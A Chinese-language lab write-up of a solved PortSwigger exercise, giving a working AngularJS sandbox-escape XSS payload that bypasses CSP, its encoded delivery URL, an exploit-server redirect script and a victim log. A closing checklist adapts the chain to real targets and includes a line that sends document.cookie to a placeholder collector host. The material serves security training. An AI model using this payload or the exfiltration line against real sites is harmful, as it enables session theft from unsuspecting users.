# XSS-01：AngularJS 沙箱逃逸 + CSP 绕过（EXPERT，Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger · Reflected XSS with AngularJS sandbox escape and CSP |
| 实例 | `0a6000900450843c802767b2000e005e.web-security-academy.net` |
| Exploit server | `exploit-0ae7002204b7849380fe662b01d30041.exploit-server.net` |
| 目标 | 绕过 CSP、逃出 AngularJS 沙箱，弹 `document.cookie` |
| 结果 | **Solved**（投递后 3 秒，受害者 `Chrome/158` 命中 `/exploit/`） |

## 一、环境判读

```
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'unsafe-inline' 'self'
<body ng-app ng-csp>
<script src="/resources/js/angular_1-4-4.js">
GET /?search=<原样反射>
```

三条结论：

1. `script-src 'self'` 没有 `'unsafe-inline'` / `'unsafe-eval'` —— 内联 `<script>`、`onerror=` 全部会被浏览器拦。
2. `ng-csp` 让 AngularJS 走**解释器**（不用 `new Function`），所以缺 `'unsafe-eval'` 也不影响 Angular 表达式求值。
3. 搜索词原样进 HTML，可以注入带 Angular 指令的元素。

## 二、Payload

解码后：

```html
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```

投递 URL：

```
https://<LAB>/?search=%3Cinput%20id%3Dx%20ng-focus%3D%24event.composedPath%28%29%7CorderBy%3A%27%28z%3Dalert%29%28document.cookie%29%27%3E#x
```

## 三、每一层是怎么过的

| 关卡 | 为什么过 / 为什么不过 |
|---|---|
| CSP `script-src 'self'` | 挡的是浏览器自己执行的内联脚本与内联事件处理器；**Angular 指令由框架编译执行，不经过这条规则** |
| `ng-focus` 触发 | URL 里的 `#x` 让 `<input id=x>` 获得焦点，`ng-focus` 立即触发，受害者无需点击 |
| Angular 沙箱（1.4.4） | 表达式不能直接写 `window` / `constructor`；但 `$event.composedPath()`（Chrome）返回的数组最后一项就是 `window` |
| 过滤器逃逸 | `| orderBy:'(z=alert)(document.cookie)'`：先把 `alert` 赋给 `z`，等 `orderBy` 迭代到数组里的 `window` 时再调用 —— 调用发生在 window 作用域里，全程没有出现 `window` 字面量 |
| `'unsafe-eval'` 缺失 | `ng-csp` 已切到解释器模式，表达式不依赖 `new Function`，CSP 管不到 |

一句话：**CSP 管浏览器，管不到框架的表达式引擎；沙箱管字面量，管不到从事件对象递进来的 window。**

## 四、投递流程

```
① 反射校验：GET /?search=<payload> → 响应里原样出现 <input id=x ng-focus=...>（未转义）
② exploit server STORE：
   <script>location='https://<LAB>/?search=<encoded>#x';</script>
③ DELIVER_TO_VICTIM
④ 3 秒后首页 Solved
```

访问日志：

```
10.0.4.132  10:47:10  "GET /exploit/ HTTP/1.1" 200
  user-agent: Mozilla/5.0 (Victim) ... Chrome/158.0.0.0 Safari/537.36
```

## 五、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | CSP 与 Angular 环境 | 响应头 `script-src 'self'`；`<body ng-app ng-csp>`；`angular_1-4-4.js` |
| E2 | 搜索原样反射 | `GET /?search=<input id=x ng-focus=...>` → 响应体含相同 HTML |
| E3 | 投递页上线 | exploit server `/exploit` 返回含 `location='...'` 的页面 |
| E4 | 判分 | 受害者 UA 命中 `/exploit/`；首页 `Solved`/`Congratulations` |

证据文件：`runs/_data/m8_angular_csp.py`、`m8_home.html`。

## 六、可迁移到真实目标

```
① 页面出现 ng-app / ng-csp / angular*.js / v-* / {{ }} → 先测 CSTI
   {{7*7}} → 49 即确认表达式可求值
② 有 CSP 也继续测：CSP 只拦浏览器内联执行，框架表达式照常跑
   重点看有没有 'unsafe-inline'（挡不挡 <script>）和框架是否 ng-csp 模式
③ 沙箱逃逸的通用套路：不写 window，让 DOM/事件把 window 递进来
   $event.composedPath()[-1] / $event.path[-1] / $event.target.ownerDocument.defaultView
④ 触发方式优先级：URL fragment（#id）> autofocus > 诱导点击
⑤ 落地利用：把 alert 换成 fetch('//COLLECTOR/?'+document.cookie)
```

真实环境里这条链的危害不在"弹窗"，而在**严格 CSP 下依然能执行任意 JS**：一旦 CSTI 成立，CSP 的 `script-src` 白名单等于失效，可以直接读 cookie、发请求、做 CSRF。

## 七、教训

1. **CSP 不是 XSS 的终点**。这次 CSP 只允许 `'self'`，`<script>`、`onerror` 全废，但框架的表达式引擎把执行权又还回来了。
2. **`ng-csp` 是"能过 CSP"的关键线索**。看到它就知道 Angular 走解释器，不用 `'unsafe-eval'` 也能求值；没有它，这条 payload 大概率被 CSP 拦在 `new Function` 上。
3. **`#x` 比 `autofocus` 稳**。fragment 触发的 focus 不依赖页面加载顺序，也不怕受害者已经点过页面。
4. **投递前先自证反射**。先确认 `<input ...>` 原样出现在响应里，再 store + deliver；否则投递失败分不清是"反射被转义"还是"payload 逻辑不对"。
